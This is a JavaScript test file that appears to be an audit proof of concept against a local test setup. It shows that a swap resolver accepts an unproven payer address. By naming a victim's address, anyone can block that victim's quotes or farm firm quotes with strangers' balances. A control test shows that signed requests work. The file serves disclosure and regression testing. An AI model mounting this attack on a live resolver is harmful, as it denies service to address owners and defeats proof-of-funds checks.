// PoC 2 (Medium). Proof of funds and the per-payer cap read the address a request NAMES as payer
// (userIce on a sale, userEvm on a purchase); nothing in the request proves its author controls it.
// (a) Anyone names a victim's funded address twice: the resolver then refuses the victim's own
//     requests ("this address already has open quotes"), for as long as the attacker repeats it
//     (one 14-bit proof of work per request, no funds).
// (b) Anyone names well-funded addresses it does not control and farms firm quotes with no capital
//     at all: proof of funds is passed with somebody else's balance, so the "free keys and made-up
//     addresses get no quote" rule (R-6) does not hold.
// Asserts the attack SUCCEEDS on r10.
import { test } from "node:test";
import assert from "node:assert/strict";
import { setup, newSecret, iceAddress, ROOT } from "./lib/env.mjs";

test("naming a victim's address uses up its quotes; strangers' balances pass proof of funds", async () => {
  const env = await setup();
  try {
    // The victim: an IceRoot address with 5 000 ROOT, and its own Ethereum address.
    const victimIce = await iceAddress("7a".repeat(32));
    env.ice.setBalance(victimIce, 5_000n * ROOT);
    const victimEvm = env.evm.accounts[6];
    // The attacker holds nothing anywhere, and names the victim's IceRoot address as the payer.
    const junkEvm = `0x${"de".repeat(20)}`;
    for (let i = 0; i < 2; i++) {
      const r = await env.request({ side: "sell", rootAmount: 1_000n * ROOT, userIce: victimIce, userEvm: junkEvm, hashLock: newSecret().hashLock });
      assert.ok(await env.waitQuote(r.request.id), "a request naming the victim's funded address is quoted");
    }
    // The victim now asks for a quote for real: refused.
    const mine = await env.request({ side: "sell", rootAmount: 1_000n * ROOT, userIce: victimIce, userEvm: victimEvm, hashLock: newSecret().hashLock });
    assert.equal(await env.waitQuote(mine.request.id, 3000), null, "the victim's own request is refused");

    // (b) Farming with other people's balances: ten unrelated funded addresses, zero capital.
    let farmed = 0;
    for (let i = 0; i < 10; i++) {
      const whale = await iceAddress(`${(i + 16).toString(16)}`.padEnd(64, "9"));
      env.ice.setBalance(whale, 2_000n * ROOT);
      const r = await env.request({ side: "sell", rootAmount: 2_000n * ROOT, userIce: whale, userEvm: junkEvm, hashLock: newSecret().hashLock });
      if (await env.waitQuote(r.request.id, 3000)) farmed++;
    }
    console.log(`firm quotes obtained with other people's balances: ${farmed} of 10`);
    assert.ok(farmed >= 9, "quotes farmed without holding anything");
  } finally {
    await env.close();
  }
});

// The same on a purchase: the payer is the EVM address the request names. A rich address nobody
// in the attack controls passes proof of funds, and its owner's own purchases are then refused.
test("purchases: a stranger's EVM balance passes proof of funds and blocks the stranger's quotes", async () => {
  const env = await setup();
  try {
    const whale = env.evm.accounts[7]; // 10 000 ETH, not used by the attacker for anything
    const ice = await iceAddress("7b".repeat(32));
    for (let i = 0; i < 2; i++) {
      const r = await env.request({ side: "buy", rootAmount: 1_000n * ROOT, userIce: ice, userEvm: whale, hashLock: newSecret().hashLock });
      assert.ok(await env.waitQuote(r.request.id), "quoted on the strength of the whale's balance");
    }
    const own = await env.request({ side: "buy", rootAmount: 1_000n * ROOT, userIce: ice, userEvm: whale, hashLock: newSecret().hashLock });
    assert.equal(await env.waitQuote(own.request.id, 3000), null, "the whale's own purchase is refused");
  } finally {
    await env.close();
  }
});

// Control (passes before and after patch 02): a purchase signed by its paying address is quoted.
test("control: a purchase whose paying address signs the request is quoted", async () => {
  const { makeRequest } = await import("../../src/board/events.mjs");
  const { boardPublicKey, newBoardKey } = await import("../../src/board/nostr.mjs");
  const { payerMessage } = await import("../../src/protocol.mjs").then((x) => ({ payerMessage: x.payerMessage ?? (() => "unused") }));
  const env = await setup();
  try {
    const payer = env.evm.accounts[8];
    const ice = await iceAddress("7c".repeat(32));
    const boardSecret = newBoardKey();
    const r0 = { side: "buy", rootAmount: String(1_000n * ROOT), userIce: ice, userEvm: payer, token: "0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE", escrow: env.evm.escrow.address, evmChainId: 31337, iceGenesis: env.market.iceGenesis, hashLock: newSecret().hashLock };
    const expiresAt = Math.floor(Date.now() / 1000) + 900;
    const payerSig = await env.evm.wallet(8).signMessage({ account: payer, message: payerMessage({ ...r0, expiresAt }, boardPublicKey(boardSecret)) });
    const ev = makeRequest(boardSecret, r0, { expiresAt, payerSig });
    await env.userPool.publish(ev);
    assert.ok(await env.waitQuote(ev.id), "a signed purchase is quoted");
  } finally {
    await env.close();
  }
});
